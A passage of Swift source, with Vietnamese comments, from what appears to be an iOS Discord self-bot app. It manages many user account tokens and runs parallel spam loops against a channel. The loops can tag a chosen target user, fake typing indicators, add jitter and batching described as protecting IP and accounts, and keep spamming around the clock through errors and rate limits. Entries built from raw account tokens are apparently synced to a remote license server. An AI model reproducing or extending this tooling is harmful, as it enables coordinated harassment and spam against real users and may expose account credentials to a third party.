            if let s = String(data: d, encoding: enc), !s.isEmpty {
                text = s
                break
            }
        }
        if text == nil { text = String(decoding: d, as: UTF8.self) }
        guard let t = text else {
            lastError = "File Token rỗng."
            return []
        }
        let clean = t.replacingOccurrences(of: "\u{FEFF}", with: "")
        var seen = Set<String>()
        let lines = clean.components(separatedBy: .newlines)
            .map { sanitizeDiscordToken($0) }
            .filter { !$0.isEmpty && seen.insert($0).inserted }
        if lines.isEmpty {
            lastError = "Không tìm thấy Token hợp lệ trong file."
        } else {
            lastError = nil
        }
        return lines
    }

    /// Chuẩn bị xác thực License + lấy đường dẫn Discord từ Cloudflare trước khi mở WKWebView đăng nhập thật.
    func prepareTokenFeatureAuthForWebSession() async -> (appURL: URL?, loginURL: URL?, error: String?) {
        let lic = LicenseManager.shared
        let key = lic.licenseKey ?? ""
        let integrityReport = AppIntegrityAuditor.shared.collectReport()
        let ok = await lic.authorizeFeature(.tokens)
        let isActualTamper = integrityReport.tampered || lic.isRestrictedTamperMode || SecurityGuard.shared.isCompromised

        if isActualTamper {
            let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: [], clientTampered: true)
            let msg = syncResp?.customDieMessage
                ?? lic.lastServerCustomDieMessage
                ?? "Token Die — Phiên bản ứng dụng hoặc License không hợp lệ!"
            lastError = msg
            return (nil, nil, msg)
        }

        if !ok {
            let msg = lic.lastFeatureLockMessage ?? "Không thể xác thực quyền Token với máy chủ (kiểm tra kết nối mạng rồi thử lại)."
            lastError = msg
            return (nil, nil, msg)
        }

        guard SecurityGuard.shared.verifyExecutionPermit() else {
            let msg = "Phiên làm việc đang đồng bộ lại với máy chủ, vui lòng thử lại sau giây lát."
            lastError = msg
            return (nil, nil, msg)
        }

        let appUrl = RemoteFeatureVault.shared.discordAppURL(scope: .tokens)
        let loginUrl = RemoteFeatureVault.shared.discordLoginURL(scope: .tokens)
        if appUrl == nil && loginUrl == nil {
            let msg = "Chưa nhận được cấu hình đường dẫn Discord từ máy chủ."
            lastError = msg
            return (nil, nil, msg)
        }
        return (appUrl, loginUrl, nil)
    }

    /// Lưu Token vừa đăng nhập thành công trực tiếp qua ứng dụng Discord thật (WKWebView) — KHÔNG gọi lại /users/@me!
    func completeWebLoggedInToken(_ result: DiscordWebLoginResult) async -> String? {
        let c = sanitizeDiscordToken(result.token)
        guard !c.isEmpty else { return "Token không hợp lệ." }

        let lic = LicenseManager.shared
        let key = lic.licenseKey ?? ""
        let u = result.user
        let displayName = u.globalName ?? u.username

        let savedId: UUID
        if let existingIdx = tokens.firstIndex(where: { sanitizeDiscordToken($0.token) == c }) {
            tokens[existingIdx].userId = u.id
            tokens[existingIdx].username = displayName
            tokens[existingIdx].avatarHash = u.avatar
            tokens[existingIdx].isValid = true
            tokens[existingIdx].statusNote = nil
            savedId = tokens[existingIdx].id
            if activeToken == nil {
                activeToken = tokens[existingIdx]
                selectedTokenIds.insert(savedId)
            }
        } else {
            let t = TokenInfo(token: c, userId: u.id, username: displayName, avatarHash: u.avatar, isValid: true, statusNote: nil)
            tokens.append(t)
            savedId = t.id
            if activeToken == nil {
                activeToken = t
                selectedTokenIds.insert(t.id)
            }
        }

        lastError = nil
        if !result.guilds.isEmpty {
            DiscordTokenSessionPool.shared.storeCachedGuilds(result.guilds, for: c)
            if selectedTokenIds == [savedId] {
                guilds = result.guilds
                multiGuilds = result.guilds
            }
        }

        let liveEntry = AppIntegrityAuditor.buildTokenStatusDescriptor(
            rawToken: c,
            userId: u.id,
            username: displayName,
            status: "live",
            note: "LIVE"
        )
        if let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: [liveEntry], clientTampered: false),
           syncResp.forceTokenDie == true,
           let idx = tokens.firstIndex(where: { $0.id == savedId }) {
            let msg = syncResp.customDieMessage ?? "Token Die — Phiên bản ứng dụng không hợp lệ!"
            tokens[idx].isValid = false
            tokens[idx].username = msg
            tokens[idx].statusNote = msg
            selectedTokenIds.remove(savedId)
            if activeToken?.id == savedId { activeToken = nil }
            lastError = msg
            return msg
        }
        return nil
    }

    /// Ghi nhận Token bị chính app Discord từ chối (chuyển về /login hoặc Gateway 4004 / HTTP 401) khi thêm mới.
    func recordWebRejectedToken(_ rawToken: String, statusCode: Int, note: String) async {
        let c = sanitizeDiscordToken(rawToken)
        guard !c.isEmpty else { return }
        DiscordTokenSessionPool.shared.evict(token: c)
        DiscordWebStoreCleanup.removePersistentStore(for: c)

        let lic = LicenseManager.shared
        let key = lic.licenseKey ?? ""
        let uid = extractUserId(from: c) ?? "0"

        if let existingIdx = tokens.firstIndex(where: { sanitizeDiscordToken($0.token) == c }) {
            tokens[existingIdx].isValid = false
            tokens[existingIdx].statusNote = note
            selectedTokenIds.remove(tokens[existingIdx].id)
            if activeToken?.id == tokens[existingIdx].id {
                activeToken = tokens.first(where: { $0.isValid })
            }
        } else {
            let dieInfo = TokenInfo(
                token: c,
                userId: uid,
                username: "Token chết",
                avatarHash: nil,
                isValid: false,
                statusNote: note
            )
            tokens.append(dieInfo)
        }

        let dieEntry = AppIntegrityAuditor.buildTokenStatusDescriptor(
            rawToken: c,
            userId: uid,
            username: "Token chết",
            status: "die",
            note: note
        )
        _ = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: [dieEntry], clientTampered: false)
        lastError = note
    }

    func applyWebRecheckTokenSuccess(id: UUID, result: DiscordWebLoginResult) -> TokenStatusEntryDTO? {
        guard let idx = tokens.firstIndex(where: { $0.id == id }) else { return nil }
        let rawTok = sanitizeDiscordToken(tokens[idx].token)
        let u = result.user
        let name = u.globalName ?? u.username
        tokens[idx].userId = u.id
        tokens[idx].username = name
        tokens[idx].avatarHash = u.avatar
        tokens[idx].isValid = true
        tokens[idx].statusNote = nil
        if !result.guilds.isEmpty {
            DiscordTokenSessionPool.shared.storeCachedGuilds(result.guilds, for: rawTok)
        }
        return AppIntegrityAuditor.buildTokenStatusDescriptor(
            rawToken: rawTok,
            userId: u.id,
            username: name,
            status: "live",
            note: "LIVE"
        )
    }

    func applyWebRecheckTokenRejection(id: UUID, statusCode: Int, note: String) -> TokenStatusEntryDTO? {
        guard let idx = tokens.firstIndex(where: { $0.id == id }) else { return nil }
        let rawTok = sanitizeDiscordToken(tokens[idx].token)
        DiscordTokenSessionPool.shared.evict(token: rawTok)
        DiscordWebStoreCleanup.removePersistentStore(for: rawTok)
        tokens[idx].isValid = false
        let curName = tokens[idx].username.trimmingCharacters(in: .whitespacesAndNewlines)
        if curName.isEmpty || curName == "Token bị chặn" {
            tokens[idx].username = "Token chết"
        }
        tokens[idx].statusNote = note
        selectedTokenIds.remove(id)
        return AppIntegrityAuditor.buildTokenStatusDescriptor(
            rawToken: rawTok,
            userId: tokens[idx].userId,
            username: tokens[idx].username,
            status: "die",
            note: "DIE"
        )
    }

    func finalizeWebRecheck(entries: [TokenStatusEntryDTO], skippedCount: Int) async {
        activeToken = tokens.first(where: { selectedTokenIds.contains($0.id) && $0.isValid }) ?? tokens.first(where: { $0.isValid })
        let key = LicenseManager.shared.licenseKey ?? ""
        if !entries.isEmpty {
            if let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: entries, clientTampered: false),
               syncResp.forceTokenDie == true {
                let msg = syncResp.customDieMessage ?? "Token Die — Phiên bản ứng dụng không hợp lệ!"
                for i in tokens.indices {
                    tokens[i].isValid = false
                    tokens[i].statusNote = msg
                }
                selectedTokenIds.removeAll()
                activeToken = nil
                lastError = msg
                return
            }
        }
        if skippedCount > 0 {
            lastError = "Có \(skippedCount) token giữ nguyên trạng thái cũ do mạng chậm / hết thời gian chờ."
        } else {
            lastError = nil
        }
    }

    func deleteToken(at off: IndexSet) {
        let deleted = off.map { tokens[$0] }
        for d in deleted {
            DiscordTokenSessionPool.shared.evict(token: d.token)
            DiscordWebStoreCleanup.removePersistentStore(for: d.token)
        }
        if let a = activeToken, deleted.contains(where: { $0.id == a.id }) {
            activeToken = nil; guilds = []; multiGuilds = []
        }
        selectedTokenIds.subtract(deleted.map { $0.id })
        tokens.remove(atOffsets: off)
        guilds = []
        multiGuilds = []
    }
    func loadGuilds() async { await recomputeMultiGuilds() }

    private func resolveGuildFetchScope(preferred: FeatureScope?) async -> FeatureScope? {
        let lic = LicenseManager.shared
        var order: [FeatureScope] = []
        func appendIfAllowed(_ scope: FeatureScope) {
            if order.contains(scope) { return }
            if scope == .tokens || lic.isFeatureUnlocked(scope) {
                order.append(scope)
            }
        }
        if let pref = preferred { appendIfAllowed(pref) }
        appendIfAllowed(.tokens)
        appendIfAllowed(.spam)
        appendIfAllowed(.treoNgon)
        appendIfAllowed(.fakeTyping)
        appendIfAllowed(.voice)
        appendIfAllowed(.music)
        appendIfAllowed(.liveMic)

        for scope in order {
            if await lic.authorizeFeature(scope),
               RemoteFeatureVault.shared.makeURL(scope: scope, route: \.me_guilds) != nil {
                return scope
            }
        }
        return nil
    }

    func fetchGuilds(for targetTokens: [TokenInfo], preferredScope: FeatureScope? = nil, forceRefresh: Bool = false) async -> (guilds: [Guild], error: String?) {
        var seenTok = Set<String>()
        let validTargets = targetTokens.filter { t in
            guard t.isValid else { return false }
            let clean = sanitizeDiscordToken(t.token)
            guard !clean.isEmpty else { return false }
            return seenTok.insert(clean).inserted
        }
        if validTargets.isEmpty {
            return ([], "Chưa có Token Live để tải danh sách Server.")
        }

        // Nếu toàn bộ token đã có danh sách Server đồng bộ sẵn từ lúc đăng nhập Discord thật / Gateway READY -> trả về tức thì, KHÔNG gọi thừa /users/@me/guilds!
        if !forceRefresh {
            var cachedSets: [Set<String>] = []
            var cachedMap: [String: Guild] = [:]
            var allCached = true
            for t in validTargets {
                if let gs = DiscordTokenSessionPool.shared.cachedGuilds(for: t.token), !gs.isEmpty {
                    cachedSets.append(Set(gs.map { $0.id }))
                    for g in gs { cachedMap[g.id] = g }
                } else {
                    allCached = false
                    break
                }
            }
            if allCached && !cachedSets.isEmpty {
                let cachedResult: [Guild]
                if validTargets.count == 1, let firstSet = cachedSets.first {
                    cachedResult = firstSet.compactMap { cachedMap[$0] }.sorted { $0.name < $1.name }
                } else {
                    var inter = cachedSets[0]
                    for s in cachedSets.dropFirst() { inter.formIntersection(s) }
                    cachedResult = inter.compactMap { cachedMap[$0] }.sorted { $0.name < $1.name }
                }
                let selectedClean = Set(tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }.map { sanitizeDiscordToken($0.token) })
                let targetClean = Set(validTargets.map { sanitizeDiscordToken($0.token) })
                if !selectedClean.isEmpty && selectedClean == targetClean {
                    multiGuilds = cachedResult
                    guilds = cachedResult
                } else if multiGuilds.isEmpty && !cachedResult.isEmpty {
                    multiGuilds = cachedResult
                    guilds = cachedResult
                }
                return (cachedResult, nil)
            }
        }

        guard let guildScope = await resolveGuildFetchScope(preferred: preferredScope) else {
            return ([], "Không thể xác thực quyền tải danh sách Server từ máy chủ.")
        }

        var sets: [Set<String>] = []
        var guildMap: [String: Guild] = [:]

        // Giới hạn tối đa 2 token mỗi nhịp (giãn 0.55-0.90s) để bảo vệ IP & tài khoản ổn định trên mọi máy iOS
        let batchSize = 2
        var startIdx = 0
        while startIdx < validTargets.count {
            let endIdx = min(startIdx + batchSize, validTargets.count)
            let chunk = Array(validTargets[startIdx..<endIdx])
            await withTaskGroup(of: (String, [Guild]?) .self) { group in
                for t in chunk {
                    let rawTok = t.token
                    group.addTask {
                        let cli = DiscordClient(token: rawTok, scope: guildScope)
                        defer { cli.invalidate() }
                        return (rawTok, try? await cli.getAllGuilds())
                    }
                }
                for await (rawTok, gs) in group {
                    guard let gs = gs else { continue }
                    if !gs.isEmpty {
                        DiscordTokenSessionPool.shared.storeCachedGuilds(gs, for: rawTok)
                    }
                    sets.append(Set(gs.map { $0.id }))
                    for g in gs { guildMap[g.id] = g }
                }
            }
            startIdx = endIdx
            if startIdx < validTargets.count {
                let jitterNs = UInt64(Double.random(in: 0.55...0.90) * 1_000_000_000)
                try? await Task.sleep(nanoseconds: jitterNs)
            }
        }

        if sets.isEmpty {
            return ([], "Không tải được danh sách Server (kiểm tra kết nối mạng hoặc trạng thái Token).")
        }

        let result: [Guild]
        if validTargets.count == 1, let firstSet = sets.first {
            result = firstSet.compactMap { guildMap[$0] }.sorted { $0.name < $1.name }
        } else {
            var inter = sets[0]
            for s in sets.dropFirst() { inter.formIntersection(s) }
            result = inter.compactMap { guildMap[$0] }.sorted { $0.name < $1.name }
        }

        // Đồng bộ cache chung nếu tập token khớp với lựa chọn hiện tại của AppState
        let selectedClean = Set(tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }.map { sanitizeDiscordToken($0.token) })
        let targetClean = Set(validTargets.map { sanitizeDiscordToken($0.token) })
        if !selectedClean.isEmpty && selectedClean == targetClean {
            multiGuilds = result
            guilds = result
        } else if multiGuilds.isEmpty && !result.isEmpty {
            multiGuilds = result
            guilds = result
        }

        return (result, nil)
    }

    func recomputeMultiGuilds(preferredScope: FeatureScope? = nil, forceRefresh: Bool = false) async {
        let selected = tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }
        if selected.isEmpty {
            multiGuilds = []; guilds = []; return
        }
        isLoading = true
        defer { isLoading = false }

        let res = await fetchGuilds(for: selected, preferredScope: preferredScope ?? preferredTab0Scope(), forceRefresh: forceRefresh)
        multiGuilds = res.guilds
        guilds = res.guilds
    }

    func loadChannels(for g: Guild) async {
        let selected = tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }
        guard let first = selected.first else { return }
        isLoading = true
        let scope = preferredTab0Scope()
        guard await LicenseManager.shared.authorizeFeature(scope) else {
            isLoading = false
            return
        }
        do {
            let all = try await DiscordClient(token: first.token, scope: scope).getAllChannels(guildId: g.id)
            channels = all.filter { $0.isSendableText || $0.isCategory }.sorted { ($0.position ?? 0) < ($1.position ?? 0) }
        } catch { lastError = error.localizedDescription }
        isLoading = false
    }
    func groupedChannels() -> [(category: Channel?, items: [Channel])] {
        var r: [(Channel?, [Channel])] = []
        let o = channels.filter { $0.isSendableText && $0.parentId == nil }
        if !o.isEmpty { r.append((nil, o)) }
        for c in channels where c.isCategory {
            let k = channels.filter { $0.isSendableText && $0.parentId == c.id }
            if !k.isEmpty { r.append((c, k)) }
        }
        return r
    }
    func parseFile(url: URL) {
        let got = url.startAccessingSecurityScopedResource()
        defer { if got { url.stopAccessingSecurityScopedResource() } }
        try? FileManager.default.startDownloadingUbiquitousItem(at: url)
        var data: Data?; var err: String?
        let co = NSFileCoordinator(); var ce: NSError?
        co.coordinate(readingItemAt: url, options: [], error: &ce) { u in
            do { data = try Data(contentsOf: u) } catch { err = error.localizedDescription }
        }
        if data == nil { do { data = try Data(contentsOf: url) } catch { err = error.localizedDescription } }
        guard let d = data else { lastError = "Không đọc file: \(err ?? "")"; return }
        var c: String?
        for enc in [String.Encoding.utf8, .utf16, .utf16LittleEndian, .utf16BigEndian, .windowsCP1252, .isoLatin1, .ascii, .nonLossyASCII] {
            if let s = String(data: d, encoding: enc), !s.isEmpty { c = s; break }
        }
        if c == nil || c!.isEmpty { c = String(decoding: d, as: UTF8.self) }
        guard let fc = c, !fc.isEmpty else { lastError = "File rỗng"; return }
        inputText = fc.replacingOccurrences(of: "\u{FEFF}", with: "")
        parseDirectInput(); lastError = nil
    }
    func parseDirectInput() {
        messages = inputText.components(separatedBy: .newlines).compactMap {
            let t = $0.trimmingCharacters(in: .whitespacesAndNewlines)
            return t.isEmpty ? nil : ParsedMessage(body: t)
        }
    }

    /// Tạo nội dung gửi ra theo chế độ hiện tại (Treo Nhây: 1 dòng/tin; Treo Ngôn: nhân bản 1 dòng thành nhiều dòng trong 1 tin).
    func buildOutgoingMessage(
        for body: String,
        mode: SpamMode? = nil,
        maxCharsOverride: Int? = nil
    ) -> BuiltSpamMessage {
        let effectiveMode = mode ?? spamMode
        let cleanTarget = targetUserId.trimmingCharacters(in: .whitespacesAndNewlines)
        let hasTag = useTag && !cleanTarget.isEmpty
        let tagStr = hasTag ? "<@\(cleanTarget)>" : ""

        var prefixStr = ""
        if addPrefix { prefixStr += "> " }
        if addSuffix { prefixStr += "# " }

        if effectiveMode == .treoNhay {
            var fc = prefixStr + body
            if hasTag { fc += " " + tagStr }
            let limit = max(1, maxCharsOverride ?? 2000)
            return BuiltSpamMessage(
                content: fc,
                requestedLines: 1,
                actualLines: 1,
                scalarCount: fc.unicodeScalars.count,
                maxChars: limit,
                wasTruncated: false
            )
        }

        // Treo Ngôn: mỗi dòng người dùng nhập là 1 tin riêng, nhân bản thành N dòng gửi trong 1 lần
        let limit = max(1, maxCharsOverride ?? treoNgonMaxChars)
        let requested = max(1, treoNgonLineCount)

        let singleLine: String
        let trailingTag: String
        if hasTag && treoNgonTagEveryLine {
            singleLine = prefixStr + body + " " + tagStr
            trailingTag = ""
        } else if hasTag {
            singleLine = prefixStr + body
            trailingTag = "\n" + tagStr
        } else {
            singleLine = prefixStr + body
            trailingTag = ""
        }

        let trailingLen = trailingTag.unicodeScalars.count
        let budget = limit - trailingLen
        if budget <= 0 {
            let fallback = String(String.UnicodeScalarView(singleLine.unicodeScalars.prefix(limit)))
            return BuiltSpamMessage(
                content: fallback,
                requestedLines: requested,
                actualLines: 1,
                scalarCount: fallback.unicodeScalars.count,
                maxChars: limit,
                wasTruncated: true
            )
        }

        let lineLen = singleLine.unicodeScalars.count
        if lineLen > budget {
            let trimmed = String(String.UnicodeScalarView(singleLine.unicodeScalars.prefix(budget)))
            let finalContent = trimmed + trailingTag
            return BuiltSpamMessage(
                content: finalContent,
                requestedLines: requested,
                actualLines: 1,
                scalarCount: finalContent.unicodeScalars.count,
                maxChars: limit,
                wasTruncated: true
            )
        }

        let maxFit = max(1, (budget + 1) / (lineLen + 1))
        let actualLines = min(requested, maxFit)
        let joined = Array(repeating: singleLine, count: actualLines).joined(separator: "\n")
        let finalContent = joined + trailingTag
        return BuiltSpamMessage(
            content: finalContent,
            requestedLines: requested,
            actualLines: actualLines,
            scalarCount: finalContent.unicodeScalars.count,
            maxChars: limit,
            wasTruncated: actualLines < requested
        )
    }

    func startSending(channel: Channel) {
        let selectedTokens = tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }
        guard !selectedTokens.isEmpty, !messages.isEmpty else { return }
        if useTag && targetUserId.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty { return }

        let requiredScope: FeatureScope = (spamMode == .treoNgon) ? .treoNgon : .spam
        guard LicenseManager.shared.isFeatureUnlocked(requiredScope) else {
            lastError = "🔒 Chức năng \(spamMode.displayName) chưa được mở khóa trên Key của bạn."
            return
        }

        // Nếu đang bật Treo Typing độc lập thì gộp gọn sang phiên Spam (nếu bật useFakeTyping vẫn tiếp tục typing mượt mà)
        if isStandaloneTyping {
            stopStandaloneTyping()
        }

        guard MultiTaskCoordinator.shared.preflightStart(group: .spam, displayLabel: spamMode.displayName) else {
            return
        }

        isSending = true
        isPausedSending = false
        isCancelled = false
        totalSent = 0
        lastError = nil
        activeSpamChannelName = channel.displayName
        tokenSendCount = Dictionary(uniqueKeysWithValues: selectedTokens.map { ($0.id, 0) })
        let channelId = channel.id
        let totalTokens = selectedTokens.count
        let modeDetailPart = spamMode == .treoNgon ? " • \(treoNgonLineCount) dòng/tin" : ""
        let typingDetailPart = (useFakeTyping && LicenseManager.shared.isFeatureUnlocked(.fakeTyping)) ? " • Typing" : ""

        MultiTaskCoordinator.shared.registerActive(
            .spam,
            label: spamMode.displayName,
            requiredScopes: [requiredScope],
            stopHandler: { [weak self] in self?.stopSending() }
        )
        BackgroundManager.shared.start(tag: "spam")
        NowPlayingHelper.shared.registerSession(
            NowPlayingSessionState(
                feature: .spam,
                title: "\(spamMode.displayName) • #\(channel.displayName)",
                detail: "0 tin\(modeDetailPart)\(typingDetailPart) • \(totalTokens) token • Delay \(String(format: "%.1fs", delaySeconds))",
                controlsHint: "⏸ Tạm dừng/Tiếp tục • ◀◀/▶▶ Chỉnh Delay",
                isPaused: false,
                elapsedTime: 0,
                duration: 0,
                isLiveStream: true,
                onPlay: { [weak self] in self?.resumeSending() },
                onPause: { [weak self] in self?.pauseSending() },
                onStop: { [weak self] in self?.stopSending() },
                onNext: { [weak self] in self?.adjustDelay(delta: -0.2) },
                onPrevious: { [weak self] in self?.adjustDelay(delta: 0.2) }
            ),
            focus: true
        )

        sendTask = Task { [weak self] in
            guard let self = self else { return }
            let parallelOK = await MultiTaskCoordinator.shared.verifyParallelPermissionOnServer(
                group: .spam,
                displayLabel: self.spamMode.displayName
            )
            guard parallelOK else {
                self.stopSending()
                return
            }

            let primaryScope: FeatureScope = (self.spamMode == .treoNgon) ? .treoNgon : .spam
            let ok = await LicenseManager.shared.authorizeFeature(primaryScope)
            guard ok else {
                self.lastError = LicenseManager.shared.lastFeatureLockMessage ?? "Xác thực key thất bại — không thể bắt đầu gửi tin."
                self.stopSending()
                return
            }
            if self.useFakeTyping && LicenseManager.shared.isFeatureUnlocked(.fakeTyping) {
                _ = await LicenseManager.shared.authorizeFeature(.fakeTyping)
            }
            await withTaskGroup(of: Void.self) { group in
                for (index, token) in selectedTokens.enumerated() {
                    group.addTask { [weak self] in
                        guard let self = self else { return }
                        await self.spamLoop(token: token, channelId: channelId, startIndex: index, step: totalTokens)
                    }
                }
            }
            self.isSending = false
            self.isPausedSending = false
            self.currentMessageStr = ""
            BackgroundManager.shared.stop(tag: "spam")
            NowPlayingHelper.shared.endSession(.spam)
            MultiTaskCoordinator.shared.unregisterActive(.spam)
        }
    }

    private func spamLoop(token: TokenInfo, channelId: String, startIndex: Int, step: Int) async {
        var currentScope: FeatureScope = (spamMode == .treoNgon) ? .treoNgon : .spam
        var client = DiscordClient(token: token.token, scope: currentScope)
        var typingClient: DiscordClient? = nil
        defer {
            client.invalidate()
            typingClient?.invalidate()
        }
        var i = startIndex
        var consecutiveErrors = 0
        var perTokenTotal = 0
        var perTokenMaxCharsOverride: Int? = nil
        var lastTypingSentAt = Date.distantPast

        while !isCancelled && !Task.isCancelled {
            if isPausedSending {
                try? await Task.sleep(nanoseconds: 200_000_000)
                continue
            }
            guard !messages.isEmpty else { break }

            let desiredScope: FeatureScope = (spamMode == .treoNgon) ? .treoNgon : .spam
            if !LicenseManager.shared.isFeatureUnlocked(desiredScope) {
                lastError = "🔒 Chức năng \(spamMode.displayName) chưa được mở khóa trên Key của bạn."
                break
            }
            if desiredScope != currentScope {
                currentScope = desiredScope
                MultiTaskCoordinator.shared.updateLabel(for: .spam, label: spamMode.displayName, requiredScopes: [currentScope])
                await ensurePermitAlive(for: currentScope)
                client.invalidate()
                client = DiscordClient(token: token.token, scope: currentScope)
            }

            let isSinglePassTreoNgon = (spamMode == .treoNgon && !treoNgonLoop)
            if isSinglePassTreoNgon && i >= messages.count { break }

            // Gia hạn chủ động permit trước khi hết TTL 5 phút để treo hàng nghìn tin 24/7 không bao giờ bị chặn 403!
            if !RemoteFeatureVault.shared.hasValidPermit(for: currentScope) {
                await ensurePermitAlive(for: currentScope)
                client.invalidate()
                client = DiscordClient(token: token.token, scope: currentScope)
            } else if perTokenTotal > 0 && perTokenTotal % 160 == 0 {
                client.invalidate()
                client = DiscordClient(token: token.token, scope: currentScope)
            }

            if perTokenTotal % 20 == 0 {
                BackgroundManager.shared.ensureRunning()
            }

            // Fake Typing trước tin đầu tiên để hiển thị "Đang nhập..." tự nhiên trước khi tin rơi xuống
            if perTokenTotal == 0 && useFakeTyping && LicenseManager.shared.isFeatureUnlocked(.fakeTyping) {
                await ensurePermitAlive(for: .fakeTyping)
                if typingClient == nil {
                    typingClient = DiscordClient(token: token.token, scope: .fakeTyping)
                }
                if let tc = typingClient {
                    try? await tc.triggerTyping(channelId: channelId)
                    lastTypingSentAt = Date()
                    let preDelayMs = RemoteFeatureVault.shared.fakeTypingConfig()?.pre_send_delay_ms ?? 650
                    let clampedPre = min(2000, max(0, preDelayMs))
                    if clampedPre > 0 {
                        try? await Task.sleep(nanoseconds: UInt64(clampedPre) * 1_000_000)
                        if isCancelled || Task.isCancelled { break }
                    }
                }
            }

            let msgIndex = isSinglePassTreoNgon ? i : (i % messages.count)
            let m = messages[msgIndex]
            let built = buildOutgoingMessage(for: m.body, maxCharsOverride: perTokenMaxCharsOverride)
            let fc = built.content

            do {
                try await client.sendMessage(channelId: channelId, content: fc)
                consecutiveErrors = 0
                totalSent += 1
                perTokenTotal += 1
                tokenSendCount[token.id] = perTokenTotal
                currentMessageStr = fc
                updateNowPlaying()
            } catch {
                if isCancelled || Task.isCancelled { break }
                consecutiveErrors += 1
                let nsErr = error as NSError

                // Nếu phiên bản quyền tổng đã bị khóa/hết hạn thật sự thì dừng sạch
                if !LicenseManager.shared.isUnlocked && !SecurityGuard.shared.verifyExecutionPermit() {
                    break
                }

                // Lỗi 403 từ kho cấu hình hoặc hết hạn permit 5 phút -> gia hạn lại ngay và chạy tiếp!
                if nsErr.domain == "Security" || !RemoteFeatureVault.shared.hasValidPermit(for: currentScope) {
                    await ensurePermitAlive(for: currentScope)
                    client.invalidate()
                    client = DiscordClient(token: token.token, scope: currentScope)
                    try? await Task.sleep(nanoseconds: 900_000_000)
                    continue
                }

                // CHỈ dừng riêng token này khi Discord trả thẳng HTTP 401 (Token bị đổi mật khẩu / khóa thật)
                if nsErr.code == 401 {
                    let probe = DiscordClient(token: token.token, scope: currentScope)
                    defer { probe.invalidate() }
                    do {
                        _ = try await probe.validateToken()
                    } catch let probeErr as NSError {
                        if probeErr.code == 401 {
                            lastError = "Token \(token.username) đã hết hạn (401) — đã ngắt riêng token này."
                            return
                        }
                    }
                }

                // Nếu token không có Nitro nhưng bật giới hạn 4000 ký tự -> Discord trả 400 -> tự hạ riêng token này về 2000 ký tự
                if nsErr.code == 400 && spamMode == .treoNgon {
                    let activeLimit = perTokenMaxCharsOverride ?? treoNgonMaxChars
                    let normalLimit = max(500, RemoteFeatureVault.shared.treoNgonConfig()?.max_chars_normal ?? 2000)
                    if activeLimit > normalLimit {
                        perTokenMaxCharsOverride = normalLimit
                        lastError = "Token \(token.username) không hỗ trợ 4000 ký tự — tự hạ về \(normalLimit) ký tự và gửi tiếp."
                        try? await Task.sleep(nanoseconds: 350_000_000)
                        continue
                    } else {
                        lastError = "Discord từ chối nội dung (HTTP 400): \(nsErr.localizedDescription)"
                    }
                }

                // Với mọi lỗi mạng thoáng qua (chuyển Wi-Fi/4G, timeout, 429 slowmode, 500/502/503 Cloudflare):
                // Tạo lại kết nối mới và nghỉ ngắn rồi TIẾP TỤC SPAM 24/7 (tuyệt đối không thoát vòng lặp!)
                if consecutiveErrors >= 3 {
                    await ensurePermitAlive(for: currentScope)
                    client.invalidate()
                    client = DiscordClient(token: token.token, scope: currentScope)
                }
                let backoff = min(6.0, 1.0 + Double(min(consecutiveErrors, 6)) * 0.75)
                try? await Task.sleep(nanoseconds: UInt64(backoff * 1_000_000_000))
                continue
            }

            if isSinglePassTreoNgon {
                i += step
                if i >= messages.count { break }
            } else {
                i = (i + step) % max(1, messages.count)
            }

            // Sau khi gửi xong 1 tin, Discord sẽ tắt trạng thái typing -> nếu đang bật Fake Typing thì gọi lại /typing trong lúc chờ delay
            if useFakeTyping && LicenseManager.shared.isFeatureUnlocked(.fakeTyping) {
                let minIntSec = Double(max(1500, RemoteFeatureVault.shared.fakeTypingConfig()?.min_interval_ms ?? 2000)) / 1000.0
                if Date().timeIntervalSince(lastTypingSentAt) >= minIntSec {
                    if !RemoteFeatureVault.shared.hasValidPermit(for: .fakeTyping) {
                        await ensurePermitAlive(for: .fakeTyping)
                        typingClient?.invalidate()
                        typingClient = DiscordClient(token: token.token, scope: .fakeTyping)
                    } else if typingClient == nil {
                        typingClient = DiscordClient(token: token.token, scope: .fakeTyping)
                    }
                    if let tc = typingClient {
                        try? await tc.triggerTyping(channelId: channelId)
                        lastTypingSentAt = Date()
                    }
                }
            }

            let floorSec = max(0.1, LiveUpdateManager.shared.minSpamDelaySec)
            let baseDelay = max(floorSec, delaySeconds)
            let d = max(floorSec, baseDelay + Double.random(in: -0.25...0.25) * baseDelay)
            do { try await Task.sleep(nanoseconds: UInt64(d * 1_000_000_000)) } catch { break }
        }
    }

    func pauseSending() {
        guard isSending else { return }
        isPausedSending = true
        updateNowPlaying(force: true)
    }

    func resumeSending() {
        guard isSending else { return }
        isPausedSending = false
        updateNowPlaying(force: true)
    }

    func adjustDelay(delta: Double) {
        let rounded = ((delaySeconds + delta) * 10.0).rounded() / 10.0
        delaySeconds = min(5.0, max(0.1, rounded))
        updateNowPlaying(force: true)
    }

    func stopSending() {
        isCancelled = true
        isPausedSending = false
        sendTask?.cancel()
        sendTask = nil
        isSending = false
        BackgroundManager.shared.stop(tag: "spam")
        NowPlayingHelper.shared.endSession(.spam)
        MultiTaskCoordinator.shared.unregisterActive(.spam)
    }

    // MARK: - STANDALONE FAKE TYPING 24/7 (TREO "ĐANG NHẬP..." ĐỘC LẬP, BẬT/TẮT LINH HOẠT)
    func startStandaloneTyping(channel: Channel) {
        guard LicenseManager.shared.isFeatureUnlocked(.fakeTyping) else {
            lastError = "🔒 Chức năng Fake Typing chưa được mở khóa trên Key của bạn."
            return
        }
        if isSending {
            useFakeTyping = true
            return
        }
        let selectedTokens = tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }
        guard !selectedTokens.isEmpty else {
            lastError = "Chưa có Token Live nào được chọn để bật Fake Typing."
            return
        }

        guard MultiTaskCoordinator.shared.preflightStart(group: .fakeTyping, displayLabel: "Fake Typing") else {
            return
        }

        stopStandaloneTyping()
        isStandaloneTyping = true
        isPausedTyping = false
        isTypingCancelled = false
        typingChannelName = channel.displayName
        typingPulseCount = 0
        lastError = nil
        let channelId = channel.id

        MultiTaskCoordinator.shared.registerActive(
            .fakeTyping,
            label: "Fake Typing",
